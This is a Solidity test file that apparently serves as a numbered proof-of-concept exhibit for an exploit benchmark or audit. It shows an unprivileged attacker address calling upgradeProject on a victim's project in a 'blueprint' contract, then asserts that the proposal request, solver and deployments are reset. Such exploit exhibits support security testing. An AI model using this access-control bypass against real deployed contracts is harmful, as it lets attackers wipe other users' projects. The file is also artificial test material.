// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_579_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    string constant REC = "base64RecParam";
    string constant URL = "serverURL";

    function _setupVictimProject() private returns (bytes32 projectId) {
        projectId = keccak256("victim-project");
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(projectId, REC, URL);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 projectId = _setupVictimProject();
        (, bytes32 reqBefore, ) = blueprint.getProjectInfo(projectId);
        assertTrue(reqBefore != bytes32(0), "no active proposal request");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projectId);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 reqAfter, bytes32[] memory deploys) = blueprint.getProjectInfo(projectId);
        assertEq(reqAfter, bytes32(0), "proposal request not reset");
        assertEq(solver, address(0), "solver not reset");
        assertEq(deploys.length, 0, "deployment list not empty");
    }
}
